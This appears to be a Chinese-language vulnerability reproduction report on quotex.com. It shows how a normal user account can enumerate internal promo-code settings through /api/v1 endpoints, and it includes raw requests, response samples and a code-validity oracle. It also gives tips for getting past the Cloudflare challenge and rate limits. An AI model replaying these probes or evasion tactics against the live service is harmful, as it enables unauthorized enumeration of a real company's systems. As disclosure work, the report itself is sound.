# quotex.com 促销活动内部配置过度暴露（普通用户可枚举）

## 前置
- 目标：https://quotex.com
- 一个自建普通账号（自助注册 + 邮箱激活），无任何角色
- 认证 Cookie：laravel_session + remember_web_*
- /api/v1 前缀不在 Cloudflare 挑战范围内，curl 直连即可；/en/* 需要浏览器 TLS 指纹（curl_cffi safari15_5）

## 请求序列

### 1. 身份确认（普通用户，无管理员角色字段）
```
GET /api/v1/user/profile HTTP/1.1
Host: quotex.com
Accept: application/json
Cookie: laravel_session=<REDACTED>; remember_web_<hash>=<REDACTED>
```
→ 200，返回本人 profile。

### 2. 核心：全量活动 + settings 内部运营配置
```
GET /api/v1/cabinets/markets/promocodes HTTP/1.1
Host: quotex.com
Accept: application/json
Cookie: <同上>
```
→ 200（实测 3988 字节），data[] 每项形如：
```json
{
  "id": 427,
  "minAmount": 52.15,
  "maxAmount": 372.47,
  "percent": 30,
  "received": 15.65,
  "promocode": "DEPOSIT30",
  "settings": {
    "id": 427, "min_amount": 70, "max_bonus": 500, "percent": 30,
    "cond_factor": 100, "repeat": 0, "promocode": "DEPOSIT30",
    "date_from": "", "date_to": "2030-10-29",
    "cnt_use": 0, "cnt_user_use": 1,
    "date_created": "2020-09-29 15:00:56",
    "active": 1, "is_recommended": 0, "percent_refresh": 10,
    "only_country": "", "not_country": "", "no_dpst_bonus": 0,
    "is_market": 0, "use_affiliate": 0,
    "gift_max_level": 0, "gift_market_id": 0,
    "promocode_distr_id": null, "strategy": 2, "type": 1, "param1": 30,
    "partner_promo_code": null,
    "date_from_timestamp": null, "date_to_timestamp": 1919462400,
    "date_created_timestamp": 1601391656
  },
  "activated": 0,
  "date_created": "2020-09-29 15:00:56",
  "label": "DEPOSIT30 (30%)",
  "date_active": 1, "date_expired": 0, "date_execute": null,
  "expired": 0, "active_now": false, "hold": false,
  "date_activated_timestamp": null, "date_deposited_timestamp": null,
  "date_execute_timestamp": null, "date_created_timestamp": 1601391656
}
```
实测同批返回：427 DEPOSIT30、3748496 DEPOSIT40、3748497 DEPOSIT50、3744401 WELCOME50；activated 全 0（列表不按"本人是否激活"过滤）。

### 3. 按 id 读单个活动详情
```
GET /api/v1/promocode/3744401 HTTP/1.1
Host: quotex.com
Accept: application/json
Cookie: <同上>
```
→ 200（实测 966 字节）：activated=0, active_now=false, date_activated_timestamp=null, date_deposited_timestamp=null。

同一 id 空间还有：
```
GET /api/v1/user/profile/promocode/{id}
```

### 4. 优惠码有效性 / 门槛 / 上限 oracle
```
GET /api/v1/finance/depositsBonus?amount=100&promocode=WELCOME50 HTTP/1.1
Host: quotex.com
Accept: application/json
Cookie: <同上>
```
→ 200：
```json
{"data":{"message":"Your promocode is valid, and you get 50% bonus",
 "bonus":{"min_amount":22.35,"max_bonus":372.47,"percent":50,
          "promocode":"WELCOME50","cond_factor":100}},
 "meta":{"include":[],"custom":[]}}
```
BADCODE123 → 不回 bonus 对象，可作存在性/门槛差分。

## 判据
- 200 且 Content-Type 为 JSON（不是 SPA HTML 壳）
- data 数组非空，元素含 settings 子对象
- settings 出现运营侧字段：cnt_use / cnt_user_use / cond_factor / percent_refresh / promocode_distr_id / partner_promo_code / is_market / strategy / type

## 失败常见原因
- Cookie 失效或账号未激活邮箱 → 401 / 跳登录：先复核 /api/v1/user/profile
- 打了 /en/* 路径 → 收 HTML 壳（CF 挑战）；改打 /api/v1
- 按 id 连号扫时节奏过快 → 风控 3s 级限速，串行慢打
- 定位提醒：本接口只泄配置，不提供改余额/提现能力，不要据此推资金面结论

## 原始报文
/opt/artex/data/tasks/3/i1833/raw/np_cabinets_markets_promocodes*.json
/opt/artex/data/tasks/3/i1833/raw/np_user_profile_promocode*.json
/opt/artex/data/tasks/3/i1833/raw/dbp_amount_*_promocode_*.json
